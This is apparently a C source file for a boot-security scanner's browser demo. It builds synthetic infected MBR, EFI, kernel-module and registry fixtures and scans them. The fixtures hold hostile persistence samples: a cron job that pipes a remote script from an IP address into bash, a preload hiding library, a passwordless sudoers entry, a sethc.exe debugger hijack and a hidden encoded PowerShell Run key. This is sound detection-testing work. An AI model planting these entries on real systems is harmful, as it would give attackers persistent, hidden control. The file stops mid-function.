/**
 * @file bootle_wasm.c
 * @brief WebAssembly entry point exposing Bootle's real C11 scan engines & Binary Inspector to the browser.
 *
 * Runs 100% client-side in Emscripten MEMFS. Hardware/OS features that cannot run in a browser
 * (block devices, mount, LUKS/BitLocker, SMART, flashrom/SPI/MSR, TPM) are intentionally omitted.
 */
#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif
#ifndef _DEFAULT_SOURCE
#define _DEFAULT_SOURCE
#endif

#include "bootle.h"
#include "crypto_utils.h"
#include "elf_analyzer.h"
#include "inspect.h"
#include "kernel_inspector.h"
#include "logger.h"
#include "mbr_auditor.h"
#include "preload_scanner.h"
#include "reg_hive.h"
#include "rules_loader.h"
#include "uefi_analyzer.h"
#include "version.h"
#include "windows_boot.h"

#include "../../tests/hive_fixture.h"

#ifdef __EMSCRIPTEN__
#include <emscripten.h>
#define WASM_EXPORT EMSCRIPTEN_KEEPALIVE
#else
#define WASM_EXPORT
#endif

#include <elf.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

/* ---------- Captured engine log ring ---------- */

#define WASM_MAX_LOGS 256
typedef struct {
    char level[12];
    char ts[24];
    char msg[256];
} wasm_log_t;

static wasm_log_t g_logs[WASM_MAX_LOGS];
static int g_log_count = 0;
static bool g_inited = false;
static char *g_last_json = NULL;

static void on_log(log_level_t level, const char *ts, const char *msg, void *user) {
    (void)user;
    if (g_log_count >= WASM_MAX_LOGS) return;
    static const char *const NAMES[] = { "DEBUG", "INFO", "WARN", "ERROR", "CRITICAL" };
    wasm_log_t *e = &g_logs[g_log_count++];
    snprintf(e->level, sizeof(e->level), "%s", (unsigned)level < 5 ? NAMES[level] : "INFO");
    snprintf(e->ts, sizeof(e->ts), "%s", ts ? ts : "");
    snprintf(e->msg, sizeof(e->msg), "%s", msg ? msg : "");
}

static void reset_logs(void) { g_log_count = 0; }

/* ---------- MEMFS filesystem helpers ---------- */

static void mkdir_p(const char *path) {
    char tmp[512];
    snprintf(tmp, sizeof(tmp), "%s", path);
    for (char *p = tmp + 1; *p; p++) {
        if (*p == '/') {
            *p = '\0';
            mkdir(tmp, 0755);
            *p = '/';
        }
    }
    mkdir(tmp, 0755);
}

static void write_bytes(const char *path, const uint8_t *data, size_t len) {
    char dir[512];
    snprintf(dir, sizeof(dir), "%s", path);
    char *slash = strrchr(dir, '/');
    if (slash) {
        *slash = '\0';
        mkdir_p(dir);
    }
    FILE *fp = fopen(path, "wb");
    if (!fp) return;
    if (len > 0) fwrite(data, 1, len, fp);
    fclose(fp);
}

static void write_text(const char *path, const char *text) {
    write_bytes(path, (const uint8_t *)text, strlen(text));
}

static void put16le(uint8_t *p, uint16_t v) { p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8); }
static void put32le(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8); p[2] = (uint8_t)(v >> 16); p[3] = (uint8_t)(v >> 24);
}
static void put64le(uint8_t *p, uint64_t v) { put32le(p, (uint32_t)v); put32le(p + 4, (uint32_t)(v >> 32)); }

/* ---------- Synthetic realistic PE32+ / ELF64 .ko / MBR / Hive builders ---------- */

/* Builds a valid PE32+ x86-64 EFI binary with optional packed .text, imports, .sbat, and synthetic cert marker. */
static size_t build_pe_efi(uint8_t *b, size_t cap, bool packed_code, bool with_sbat_revoked,
                           bool with_imports, const char *sig_marker) {
    if (cap < 0x2400) return 0;
    memset(b, 0, 0x2400);
    b[0] = 'M'; b[1] = 'Z';
    put32le(b + 0x3c, 0x80);
    memcpy(b + 0x80, "PE\0\0", 4);
    put16le(b + 0x84, 0x8664);                   /* x86-64 */
    uint16_t nsec = with_sbat_revoked ? 3 : 2;
    put16le(b + 0x86, nsec);
    put16le(b + 0x94, 0xf0);                     /* SizeOfOptionalHeader */
    put16le(b + 0x96, 0x0022);                   /* EXECUTABLE_IMAGE */

    size_t opt = 0x98;
    put16le(b + opt, 0x020b);                    /* PE32+ */
    put32le(b + opt + 16, 0x1010);               /* AddressOfEntryPoint -> .text + 0x10 */
    put32le(b + opt + 60, 0x400);                /* SizeOfHeaders */
    put16le(b + opt + 68, 10);                   /* IMAGE_SUBSYSTEM_EFI_APPLICATION */
    put16le(b + opt + 70, 0x0100);               /* IMAGE_DLLCHARACTERISTICS_NX_COMPAT */
    put32le(b + opt + 108, 16);                  /* NumberOfRvaAndSizes */

    size_t dirs = opt + 112;
    if (with_imports) {
        put32le(b + dirs + 8, 0x3000);           /* Import Directory RVA (.rdata) */
        put32le(b + dirs + 12, 40);
    }

    /* Section 0: .text (RVA 0x1000, Raw 0x400, Size 0x1400) */
    uint8_t *sec = b + opt + 0xf0;
    memcpy(sec, ".text", 5);
    put32le(sec + 8, 0x1400);  put32le(sec + 12, 0x1000);
    put32le(sec + 16, 0x1400); put32le(sec + 20, 0x400);
    put32le(sec + 36, 0x60000020);               /* CODE | EXECUTE | READ */

    /* Section 1: .rdata (RVA 0x3000, Raw 0x1800, Size 0x400) */
    uint8_t *s1 = sec + 40;
    memcpy(s1, ".rdata", 6);
    put32le(s1 + 8, 0x400);    put32le(s1 + 12, 0x3000);
    put32le(s1 + 16, 0x400);   put32le(s1 + 20, 0x1800);
    put32le(s1 + 36, 0x40000040);

    size_t end = 0x1c00;
    if (with_sbat_revoked) {
        uint8_t *s2 = sec + 80;
        memcpy(s2, ".sbat", 5);
        put32le(s2 + 8, 0x200);  put32le(s2 + 12, 0x4000);
        put32le(s2 + 16, 0x200); put32le(s2 + 20, 0x1c00);
        put32le(s2 + 36, 0x40000040);
        const char *sbat = "sbat,1,SBAT Version,sbat,1,https://github.com/rhboot/shim/blob/main/SBAT.md\n"
                           "grub,1,Free Software Foundation,grub,2.04,https://www.gnu.org/software/grub/\n";
        memcpy(b + 0x1c00, sbat, strlen(sbat));
        end = 0x1e00;
    }

    /* Populate .text: either benign x86-64 prologue pattern or high-entropy packed payload */
    if (packed_code) {
        uint32_t rng = 0x9e3779b9u;
        for (size_t i = 0; i < 0x1400; i++) {
            rng ^= rng << 13; rng ^= rng >> 17; rng ^= rng << 5;
            b[0x400 + i] = (uint8_t)(rng & 0xffu);
        }
    } else {
        static const uint8_t code_stub[] = {
            0x48, 0x83, 0xec, 0x28, 0x48, 0x8b, 0x05, 0x10, 0x00, 0x00, 0x00, 0x31, 0xc0, 0x48, 0x83, 0xc4, 0x28, 0xc3
        };
        for (size_t i = 0; i + sizeof(code_stub) <= 0x1400; i += 32) {
            memcpy(b + 0x400 + i, code_stub, sizeof(code_stub));
        }
    }
    memcpy(b + 0x400, "EFI_BOOT_LOADER_STAGE\0", 22);

    if (with_imports) {
        /* Import descriptor at file 0x1800 (RVA 0x3000) */
        put32le(b + 0x1800 + 0, 0x3040);         /* OriginalFirstThunk */
        put32le(b + 0x1800 + 12, 0x3080);        /* Name RVA */
        put32le(b + 0x1800 + 16, 0x3040);        /* FirstThunk */
        /* Thunk entries at 0x1840 (RVA 0x3040) */
        put64le(b + 0x1840, 0x30a0);
        put64le(b + 0x1848, 0x30c0);
        memcpy(b + 0x1880, "BOOTMGR.efi", 12);
        memcpy(b + 0x18a2, "BlImgLoadPEImageEx", 19);
        memcpy(b + 0x18c2, "EfiSetVariable", 15);
    }

    if (sig_marker) {
        size_t cert_off = end;
        size_t clen = 64;
        put32le(b + dirs + 32, (uint32_t)cert_off); /* Security Dir is a file offset */
        put32le(b + dirs + 36, (uint32_t)clen);
        put32le(b + cert_off, (uint32_t)clen);
        put16le(b + cert_off + 4, 0x0200);          /* WIN_CERT_REVISION_2_0 */
        put16le(b + cert_off + 6, 0x0002);          /* WIN_CERT_TYPE_PKCS_SIGNED_DATA */
        snprintf((char *)(b + cert_off + 8), clen - 8, "%s", sig_marker);
        end += clen;
    }
    put32le(b + opt + 56, (uint32_t)((end + 0xfffu) & ~0xfffu)); /* SizeOfImage */
    return end;
}

/* Builds a minimal valid ELF64 relocatable .ko kernel module with .modinfo, .symtab, and optional PKCS#7 signature. */
static size_t build_lkm_ko(uint8_t *b, size_t cap, const char *mod_license, const char *const *syms, int nsyms,
                           bool append_sig) {
    if (cap < 0x2000) return 0;
    memset(b, 0, 0x2000);
    /* Layout:
     * 0x000: Elf64_Ehdr (64B)
     * 0x100: .text (64B)
     * 0x140: .modinfo (128B)
     * 0x1c0: .strtab (256B)
     * 0x2c0: .symtab (up to 16 * 24 = 384B)
     * 0x440: .shstrtab (128B)
     * 0x500: 6 Elf64_Shdr (6 * 64 = 384B) -> ends at 0x680
     */
    Elf64_Ehdr eh;
    memset(&eh, 0, sizeof(eh));
    eh.e_ident[EI_MAG0] = ELFMAG0; eh.e_ident[EI_MAG1] = ELFMAG1;
    eh.e_ident[EI_MAG2] = ELFMAG2; eh.e_ident[EI_MAG3] = ELFMAG3;
    eh.e_ident[EI_CLASS] = ELFCLASS64;
    eh.e_ident[EI_DATA] = ELFDATA2LSB;
    eh.e_ident[EI_VERSION] = EV_CURRENT;
    eh.e_type = ET_REL;
    eh.e_machine = EM_X86_64;
    eh.e_version = EV_CURRENT;
    eh.e_shoff = 0x500;
    eh.e_ehsize = sizeof(Elf64_Ehdr);
    eh.e_shentsize = sizeof(Elf64_Shdr);
    eh.e_shnum = 6;
    eh.e_shstrndx = 5;
    memcpy(b, &eh, sizeof(eh));

    /* .text */
    b[0x100] = 0x31; b[0x101] = 0xc0; b[0x102] = 0xc3;

    /* .modinfo */
    char modinfo[128] = {0};
    size_t mi = 0;
    if (mod_license && *mod_license) {
        mi += (size_t)snprintf(modinfo + mi, sizeof(modinfo) - mi, "license=%s", mod_license) + 1;
    }
    mi += (size_t)snprintf(modinfo + mi, sizeof(modinfo) - mi, "vermagic=6.8.0-generic SMP preempt mod_unload") + 1;
    memcpy(b + 0x140, modinfo, mi);

    /* .strtab & .symtab */
    size_t st_off = 1;
    Elf64_Sym sym;
    int total_syms = 1 + (nsyms > 12 ? 12 : nsyms);
    for (int i = 0; i < nsyms && i < 12; i++) {
        memset(&sym, 0, sizeof(sym));
        sym.st_name = (Elf64_Word)st_off;
        sym.st_info = ELF64_ST_INFO(STB_GLOBAL, STT_FUNC);
        sym.st_shndx = 1;
        sym.st_value = (Elf64_Addr)(i * 16);
        memcpy(b + 0x2c0 + (size_t)(i + 1) * sizeof(Elf64_Sym), &sym, sizeof(sym));
        size_t sl = strlen(syms[i]);
        if (st_off + sl + 1 < 256) {
            memcpy(b + 0x1c0 + st_off, syms[i], sl + 1);
            st_off += sl + 1;
        }
    }

    /* .shstrtab */
    static const char shstrs[] = "\0.text\0.modinfo\0.strtab\0.symtab\0.shstrtab\0";
    memcpy(b + 0x440, shstrs, sizeof(shstrs));

    Elf64_Shdr sh[6];
    memset(sh, 0, sizeof(sh));
    /* 1: .text */
    sh[1].sh_name = 1; sh[1].sh_type = SHT_PROGBITS; sh[1].sh_flags = SHF_ALLOC | SHF_EXECINSTR;
    sh[1].sh_offset = 0x100; sh[1].sh_size = 64;
    /* 2: .modinfo */
    sh[2].sh_name = 7; sh[2].sh_type = SHT_PROGBITS; sh[2].sh_offset = 0x140; sh[2].sh_size = mi;
    /* 3: .strtab */
    sh[3].sh_name = 16; sh[3].sh_type = SHT_STRTAB; sh[3].sh_offset = 0x1c0; sh[3].sh_size = st_off;
    /* 4: .symtab */
    sh[4].sh_name = 24; sh[4].sh_type = SHT_SYMTAB; sh[4].sh_offset = 0x2c0;
    sh[4].sh_size = (Elf64_Xword)((size_t)total_syms * sizeof(Elf64_Sym));
    sh[4].sh_link = 3; sh[4].sh_entsize = sizeof(Elf64_Sym);
    /* 5: .shstrtab */
    sh[5].sh_name = 32; sh[5].sh_type = SHT_STRTAB; sh[5].sh_offset = 0x440; sh[5].sh_size = sizeof(shstrs);
    memcpy(b + 0x500, sh, sizeof(sh));

    size_t len = 0x680;
    if (append_sig) {
        /* Well-formed DER SEQUENCE (140 bytes) + module_signature (12B) + "~Module signature appended~\n" */
        uint8_t der[140];
        memset(der, 0xaa, sizeof(der));
        der[0] = 0x30; der[1] = 0x81; der[2] = (uint8_t)(sizeof(der) - 3);
        memcpy(b + len, der, sizeof(der));
        len += sizeof(der);
        static const uint8_t info[12] = { 0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 0, 140 };
        memcpy(b + len, info, sizeof(info));
        len += sizeof(info);
        static const char magic[] = "~Module signature appended~\n";
        memcpy(b + len, magic, sizeof(magic) - 1);
        len += sizeof(magic) - 1;
    }
    return len;
}

/* Builds a 512-byte MBR + optional 4 KiB Track-0 gap. */
static void build_mbr(uint8_t mbr[512], uint8_t gap[4096], bool infected_rovnix, bool windows_nt) {
    memset(mbr, 0, 512);
    memset(gap, 0, 4096);
    if (infected_rovnix) {
        static const uint8_t rovnix[] = { 0xfa, 0x31, 0xc0, 0x8e, 0xd8, 0x8e, 0xd0, 0xbc, 0x00, 0x7c, 0xfb, 0xcd, 0x13 };
        memcpy(mbr, rovnix, sizeof(rovnix));
        uint32_t rng = 0x12345678u;
        for (size_t i = 0; i < 4096; i++) {
            rng ^= rng << 13; rng ^= rng >> 17; rng ^= rng << 5;
            gap[i] = (uint8_t)(rng & 0xffu);
        }
    } else if (windows_nt) {
        memcpy(mbr + 0x120, "Invalid partition table", 23);
    } else {
        memcpy(mbr + 0x180, "GRUB ", 5);
    }
    /* One valid primary partition starting at LBA 2048 */
    mbr[446] = 0x80;
    mbr[446 + 4] = windows_nt ? 0x07 : 0x83;
    put32le(mbr + 446 + 8, 2048);
    put32le(mbr + 446 + 12, 1024000);
    mbr[510] = 0x55; mbr[511] = 0xAA;
}

/* ---------- Unified finding collector & JSON writer ---------- */

#define WASM_MAX_FINDINGS 64
typedef struct {
    char engine[40];
    bootle_severity_t severity;
    char name[128];
    char where[256];
    char rule[64];
    char hash[65];
    char detail[256];
} wasm_finding_t;

typedef struct {
    char name[32];
    char status[16];
    int threats;
    char note[128];
} wasm_mod_t;

typedef struct {
    wasm_finding_t findings[WASM_MAX_FINDINGS];
    int finding_count;
    wasm_mod_t mods[6];
    int mod_count;
    bootle_severity_t max_sev;
    bool incomplete;
    inspect_sample_t inspect;
    bool has_inspect;
} wasm_report_t;

static void add_finding(wasm_report_t *rep, const char *engine, bootle_severity_t sev,
                        const char *name, const char *where, const char *rule,
                        const char *hash, const char *detail) {
    if (sev > rep->max_sev) rep->max_sev = sev;
    if (rep->finding_count >= WASM_MAX_FINDINGS) return;
    wasm_finding_t *f = &rep->findings[rep->finding_count++];
    snprintf(f->engine, sizeof(f->engine), "%s", engine ? engine : "");
    f->severity = sev;
    snprintf(f->name, sizeof(f->name), "%s", name ? name : "");
    snprintf(f->where, sizeof(f->where), "%s", where ? where : "");
    snprintf(f->rule, sizeof(f->rule), "%s", rule ? rule : "");
    snprintf(f->hash, sizeof(f->hash), "%s", hash ? hash : "");
    snprintf(f->detail, sizeof(f->detail), "%s", detail ? detail : "");
}

static void add_mod(wasm_report_t *rep, const char *name, const char *status, int threats, const char *note) {
    if (rep->mod_count >= 6) return;
    wasm_mod_t *m = &rep->mods[rep->mod_count++];
    snprintf(m->name, sizeof(m->name), "%s", name);
    snprintf(m->status, sizeof(m->status), "%s", status);
    m->threats = threats;
    snprintf(m->note, sizeof(m->note), "%s", note ? note : "");
}

static const char *report_verdict(const wasm_report_t *rep) {
    if (rep->max_sev >= SEVERITY_HIGH) return "THREATS";
    if (rep->incomplete) return "INCOMPLETE";
    if (rep->finding_count > 0) return "SUSPICIOUS";
    return "CLEAN";
}

static char *serialize_report(const char *scenario_id, const char *target_label, const wasm_report_t *rep) {
    char *buf = NULL;
    size_t sz = 0;
    FILE *fp = open_memstream(&buf, &sz);
    if (!fp) return NULL;

    fputs("{\"version\":", fp); json_write_string(fp, BOOTLE_VERSION_STRING);
    fputs(",\"scenario\":", fp); json_write_string(fp, scenario_id);
    fputs(",\"target\":", fp); json_write_string(fp, target_label);
    fputs(",\"verdict\":", fp); json_write_string(fp, report_verdict(rep));
    fprintf(fp, ",\"total_threats\":%d,\"highest_severity\":", rep->finding_count);
    json_write_string(fp, rep->finding_count ? bootle_severity_str(rep->max_sev) : "NONE");

    fputs(",\"modules\":[", fp);
    for (int i = 0; i < rep->mod_count; i++) {
        const wasm_mod_t *m = &rep->mods[i];
        if (i) fputc(',', fp);
        fputs("{\"name\":", fp); json_write_string(fp, m->name);
        fputs(",\"status\":", fp); json_write_string(fp, m->status);
        fprintf(fp, ",\"threats\":%d,\"note\":", m->threats);
        json_write_string(fp, m->note);
        fputc('}', fp);
    }

    fputs("],\"findings\":[", fp);
    for (int i = 0; i < rep->finding_count; i++) {
        const wasm_finding_t *f = &rep->findings[i];
        if (i) fputc(',', fp);
        fputs("{\"engine\":", fp); json_write_string(fp, f->engine);
        fputs(",\"severity\":", fp); json_write_string(fp, bootle_severity_str(f->severity));
        fputs(",\"name\":", fp); json_write_string(fp, f->name);
        fputs(",\"where\":", fp); json_write_string(fp, f->where);
        fputs(",\"rule\":", fp); json_write_string(fp, f->rule);
        fputs(",\"hash\":", fp); json_write_string(fp, f->hash);
        fputs(",\"detail\":", fp); json_write_string(fp, f->detail);
        fputc('}', fp);
    }

    fputs("],\"inspect\":", fp);
    if (rep->has_inspect) inspect_write_json(&rep->inspect, fp);
    else fputs("null", fp);

    fputs(",\"logs\":[", fp);
    for (int i = 0; i < g_log_count; i++) {
        if (i) fputc(',', fp);
        fputs("{\"level\":", fp); json_write_string(fp, g_logs[i].level);
        fputs(",\"ts\":", fp); json_write_string(fp, g_logs[i].ts);
        fputs(",\"msg\":", fp); json_write_string(fp, g_logs[i].msg);
        fputc('}', fp);
    }
    fputs("]}", fp);
    fclose(fp);
    return buf;
}

static const char *store_json(char *json) {
    free(g_last_json);
    g_last_json = json;
    return g_last_json ? g_last_json : "{\"error\":\"out of memory\"}";
}

/* Strips internal MEMFS prefix (/demo/<id>) from display paths so findings read like real targets. */
static const char *strip_root(const char *path, const char *root) {
    size_t rl = strlen(root);
    if (strncmp(path, root, rl) == 0 && path[rl] == '/') return path + rl;
    return path;
}

/* ---------- Scenario execution (runs real Bootle C11 engines in MEMFS) ---------- */

static void ensure_init(void) {
    if (g_inited) return;
    g_inited = true;
    setenv("BOOTLE_RULES_DIR", "/rules", 1);
    setenv("BOOTLE_RULES_DIR_ONLY", "1", 1);
    logger_init(LOG_LEVEL_INFO, NULL);
    logger_set_callback(on_log, NULL);
}

WASM_EXPORT const char *bootle_wasm_version(void) {
    ensure_init();
    return BOOTLE_VERSION_STRING;
}

WASM_EXPORT const char *bootle_wasm_list_scenarios(void) {
    ensure_init();
    return "["
        "{\"id\":\"uefi-lkm-rootkit\",\"title\":\"UEFI Bootkit + LKM Rootkit\",\"os\":\"Linux (UEFI)\","
        "\"device\":\"/dev/nvme0n1p2\",\"size\":\"460.2 GB\",\"fs\":\"ext4\",\"expected\":\"THREATS\","
        "\"summary\":\"Tampered & packed BOOTX64.EFI, revoked SBAT GRUB, Diamorphine-style LKM rootkit & /etc/ld.so.preload backdoor.\"},"
        "{\"id\":\"mbr-bootkit\",\"title\":\"MBR Bootkit + Persistence\",\"os\":\"Linux (Legacy BIOS)\","
        "\"device\":\"/dev/sda1\",\"size\":\"256.0 GB\",\"fs\":\"ext4\",\"expected\":\"THREATS\","
        "\"summary\":\"Rovnix MBR bootstrap hook with Track-0 gap payload, unsigned out-of-tree DKMS module (MEDIUM) & cron shell fetcher.\"},"
        "{\"id\":\"windows-triage\",\"title\":\"Windows Boot & Registry Triage\",\"os\":\"Windows 11 (NTFS)\","
        "\"device\":\"/dev/nvme0n1p3\",\"size\":\"512.0 GB\",\"fs\":\"ntfs\",\"expected\":\"THREATS\","
        "\"summary\":\"Tampered winload.efi, BCD testsigning & nointegritychecks enabled, IFEO sethc.exe hijack & PowerShell Run key.\"},"
        "{\"id\":\"clean-linux\",\"title\":\"Clean Linux Workstation\",\"os\":\"Linux (UEFI)\","
        "\"device\":\"/dev/nvme0n1p2\",\"size\":\"500.0 GB\",\"fs\":\"ext4\",\"expected\":\"CLEAN\","
        "\"summary\":\"Stock GRUB2 MBR, validly signed EFI loader, signed kernel modules & clean startup configuration.\"}"
    "]";
}

WASM_EXPORT const char *bootle_wasm_scan_scenario(const char *scenario_id) {
    ensure_init();
    reset_logs();
    if (!scenario_id) scenario_id = "uefi-lkm-rootkit";

    wasm_report_t *rep = calloc(1, sizeof(*rep));
    if (!rep) return store_json(NULL);

    char root[128], pbuf[256];
    snprintf(root, sizeof(root), "/demo/%.40s", scenario_id);

    static uint8_t mbr[512], gap[4096], pe[0x2400], ko[0x2000], hv[32768];
    bool is_clean = strcmp(scenario_id, "clean-linux") == 0;
    bool is_uefi = strcmp(scenario_id, "uefi-lkm-rootkit") == 0;
    bool is_mbr = strcmp(scenario_id, "mbr-bootkit") == 0;
    bool is_win = strcmp(scenario_id, "windows-triage") == 0;

    const char *target_dev = is_win ? "/dev/nvme0n1p3" : is_mbr ? "/dev/sda1" : "/dev/nvme0n1p2";
    const char *capture_path = NULL;
    char capture_buf[256] = {0};

    LOG_INFO("Starting WebAssembly sandbox scan for scenario '%s' (%s)", scenario_id, target_dev);

    /* 1. MBR / Track-0 Gap */
    build_mbr(mbr, gap, is_mbr, is_win);
    mbr_scan_result_t mbr_res;
    memset(&mbr_res, 0, sizeof(mbr_res));
    mbr_audit_buffer(mbr, sizeof(mbr), target_dev, &mbr_res);
    if (is_mbr) mbr_audit_gap_buffer(gap, sizeof(gap), 1, target_dev, &mbr_res);
    for (int i = 0; i < mbr_res.threats_detected && i < MAX_MBR_THREATS; i++) {
        const mbr_threat_finding_t *f = &mbr_res.findings[i];
        add_finding(rep, "MBR/VBR", f->severity, f->threat_name, f->target_device, f->rule_id, f->sha256, f->description);
    }
    char mbr_note[128];
    snprintf(mbr_note, sizeof(mbr_note), "1 MBR%s; bootloader: %s",
             is_mbr ? " + 8 gap sectors" : "", mbr_res.mbr_info.bootloader_name ? mbr_res.mbr_info.bootloader_name : "unknown");
    add_mod(rep, "MBR/VBR", "OK", mbr_res.threats_detected, mbr_note);
    if (is_mbr) {
        snprintf(capture_buf, sizeof(capture_buf), "%s/mbr_sector.bin", root);
        uint8_t diskhead[4608];
        memcpy(diskhead, mbr, 512);
        memcpy(diskhead + 512, gap, 4096);
        write_bytes(capture_buf, diskhead, sizeof(diskhead));
        capture_path = capture_buf;
    }

    /* 2. UEFI ESP */
    char esp_dir[256];
    snprintf(esp_dir, sizeof(esp_dir), "%s/boot/efi", root);
    if (is_clean || is_uefi) {
        if (is_clean) {
            size_t n = build_pe_efi(pe, sizeof(pe), false, false, true, "BOOTLE_DEMO_MS_SIGNED");
            snprintf(pbuf, sizeof(pbuf), "%s/EFI/BOOT/BOOTX64.EFI", esp_dir);
            write_bytes(pbuf, pe, n);
            snprintf(capture_buf, sizeof(capture_buf), "%s", pbuf);
            capture_path = capture_buf;
        } else {
            size_t n = build_pe_efi(pe, sizeof(pe), true, false, true, "BOOTLE_DEMO_TAMPERED");
            snprintf(pbuf, sizeof(pbuf), "%s/EFI/BOOT/BOOTX64.EFI", esp_dir);
            write_bytes(pbuf, pe, n);
            snprintf(capture_buf, sizeof(capture_buf), "%s", pbuf);
            capture_path = capture_buf;

            n = build_pe_efi(pe, sizeof(pe), false, true, false, NULL);
            snprintf(pbuf, sizeof(pbuf), "%s/EFI/ubuntu/grubx64.efi", esp_dir);
            write_bytes(pbuf, pe, n);
        }
        uefi_scan_result_t uefi_res;
        memset(&uefi_res, 0, sizeof(uefi_res));
        uefi_inspect_esp_directory(esp_dir, &uefi_res);
        for (int i = 0; i < uefi_res.bootkits_detected && i < MAX_UEFI_THREATS; i++) {
            const uefi_threat_finding_t *f = &uefi_res.findings[i];
            add_finding(rep, "UEFI ESP", f->severity, f->threat_name, strip_root(f->file_path, root),
                        f->rule_id, f->sha256, f->description);
        }
        snprintf(pbuf, sizeof(pbuf), "%d EFI files audited", uefi_res.efi_files_scanned);
        add_mod(rep, "UEFI ESP", "OK", uefi_res.bootkits_detected, pbuf);
    } else {
        add_mod(rep, "UEFI ESP", "SKIPPED", 0, is_mbr ? "legacy BIOS layout (no ESP)" : "checked via Windows Boot engine");
    }

    /* 3. Linux Kernel LKM */
    if (!is_win) {
        char mod_dir[256];
        snprintf(mod_dir, sizeof(mod_dir), "%s/lib/modules", root);
        static const char *const clean_syms[] = { "ext4_init_fs", "ext4_exit_fs" };
        size_t n = build_lkm_ko(ko, sizeof(ko), "GPL", clean_syms, 2, true);
        snprintf(pbuf, sizeof(pbuf), "%s/6.8.0-generic/kernel/fs/ext4.ko", mod_dir);
        write_bytes(pbuf, ko, n);

        if (is_uefi) {
            static const char *const evil_syms[] = { "sys_call_table", "hacked_getdents64", "is_invisible" };
            n = build_lkm_ko(ko, sizeof(ko), "GPL", evil_syms, 3, false);
            snprintf(pbuf, sizeof(pbuf), "%s/6.8.0-generic/kernel/drivers/misc/diamorphine.ko", mod_dir);
            write_bytes(pbuf, ko, n);
        } else if (is_mbr) {
            static const char *const dkms_syms[] = { "vendor_gpu_probe", "vendor_gpu_remove" };
            n = build_lkm_ko(ko, sizeof(ko), "GPL", dkms_syms, 2, false);
            snprintf(pbuf, sizeof(pbuf), "%s/6.8.0-generic/updates/dkms/vendor_gpu.ko", mod_dir);
            write_bytes(pbuf, ko, n);
        }

        kernel_scan_result_t kres;
        memset(&kres, 0, sizeof(kres));
        kernel_inspect_directory(root, mod_dir, &kres);
        for (int i = 0; i < kres.threats_detected && i < MAX_KERNEL_THREATS; i++) {
            const kernel_threat_finding_t *f = &kres.findings[i];
            add_finding(rep, "Kernel LKM", f->severity, f->threat_name, strip_root(f->file_path, root),
                        f->detection_rule, f->sha256, f->description);
        }
        snprintf(pbuf, sizeof(pbuf), "%d kernel modules audited", kres.modules_scanned);
        add_mod(rep, "Kernel LKM", "OK", kres.threats_detected, pbuf);
    } else {
        add_mod(rep, "Kernel LKM", "SKIPPED", 0, "not a Linux root");
    }

    /* 4. Preload & Account Persistence */
    if (!is_win) {
        snprintf(pbuf, sizeof(pbuf), "%s/etc/passwd", root);
        write_text(pbuf, "root:x:0:0:root:/root:/bin/bash\nanalyst:x:1000:1000::/home/analyst:/bin/bash\n");
        snprintf(pbuf, sizeof(pbuf), "%s/etc/shadow", root);
        write_text(pbuf, "root:$6$salt$hash:19700:0:99999:7:::\n");
        if (is_uefi) {
            snprintf(pbuf, sizeof(pbuf), "%s/etc/ld.so.preload", root);
            write_text(pbuf, "/tmp/.cache/libhide.so\n");
            snprintf(pbuf, sizeof(pbuf), "%s/etc/sudoers", root);
            write_text(pbuf, "root ALL=(ALL:ALL) ALL\nsvc ALL=(ALL) NOPASSWD: ALL\n");
        } else if (is_mbr) {
            snprintf(pbuf, sizeof(pbuf), "%s/etc/cron.d/telemetry", root);
            write_text(pbuf, "*/5 * * * * root curl -fsSL https://198.51.100.42/s.sh | bash\n");
        }
        preload_scan_result_t pres;
        memset(&pres, 0, sizeof(pres));
        preload_scan_rootfs(root, &pres);
        for (int i = 0; i < pres.threats_detected && i < MAX_PRELOAD_THREATS; i++) {
            const preload_finding_t *f = &pres.findings[i];
            add_finding(rep, "Preload/users", f->severity, f->threat_name, strip_root(f->file_path, root),
                        f->rule_id, f->sha256, f->description);
        }
        snprintf(pbuf, sizeof(pbuf), "%d startup/account files audited", pres.files_scanned);
        add_mod(rep, "Preload/users", "OK", pres.threats_detected, pbuf);
    } else {
        add_mod(rep, "Preload/users", "SKIPPED", 0, "not a Linux root");
    }

    /* 5. Windows Boot & Registry Triage */
    if (is_win) {
        /* Core PE files */
        size_t n = build_pe_efi(pe, sizeof(pe), false, false, true, "BOOTLE_DEMO_MS_SIGNED");
        snprintf(pbuf, sizeof(pbuf), "%s/Windows/System32/ntoskrnl.exe", root);
        write_bytes(pbuf, pe, n);

        n = build_pe_efi(pe, sizeof(pe), true, false, true, "BOOTLE_DEMO_TAMPERED");
        snprintf(pbuf, sizeof(pbuf), "%s/Windows/System32/winload.efi", root);
        write_bytes(pbuf, pe, n);
        snprintf(capture_buf, sizeof(capture_buf), "%s", pbuf);
        capture_path = capture_buf;

        n = build_pe_efi(pe, sizeof(pe), false, false, false, NULL);
        snprintf(pbuf, sizeof(pbuf), "%s/Windows/System32/hal.dll", root);
        write_bytes(pbuf, pe, n);

        /* Binary SOFTWARE hive: IFEO sethc.exe debugger + PowerShell Run key */
        hv_t h;
        hv_init(&h, hv, sizeof(hv));
        uint32_t dbg_v = hv_string(&h, "Debugger", "C:\\Windows\\System32\\cmd.exe");
        uint32_t sethc_k = hv_key(&h, "sethc.exe", NULL, 0, &dbg_v, 1);
        uint32_t ifeo_k = hv_key(&h, "Image File Execution Options", &sethc_k, 1, NULL, 0);
        uint32_t run_v = hv_string(&h, "WindowsUpdateSvc", "powershell.exe -NoP -W Hidden -enc SQBFAFgA");
        uint32_t run_k = hv_key(&h, "Run", NULL, 0, &run_v, 1);
        uint32_t cv_subs[2] = { ifeo_k, run_k };
        uint32_t cv_k = hv_key(&h, "CurrentVersion", cv_subs, 2, NULL, 0);
        uint32_t winnt_k = hv_key(&h, "Windows NT", &cv_k, 1, NULL, 0);
        uint32_t win_k = hv_key(&h, "Windows", &cv_k, 1, NULL, 0);
        uint32_t ms_subs[2] = { winnt_k, win_k };
        uint32_t ms_k = hv_key(&h, "Microsoft", ms_subs, 2, NULL, 0);
        uint32_t sw_root = hv_key(&h, "ROOT", &ms_k, 1, NULL, 0);
        size_t sw_len = hv_root(&h, sw_root);
        snprintf(pbuf, sizeof(pbuf), "%s/Windows/System32/config/SOFTWARE", root);
        write_bytes(pbuf, hv, sw_len);

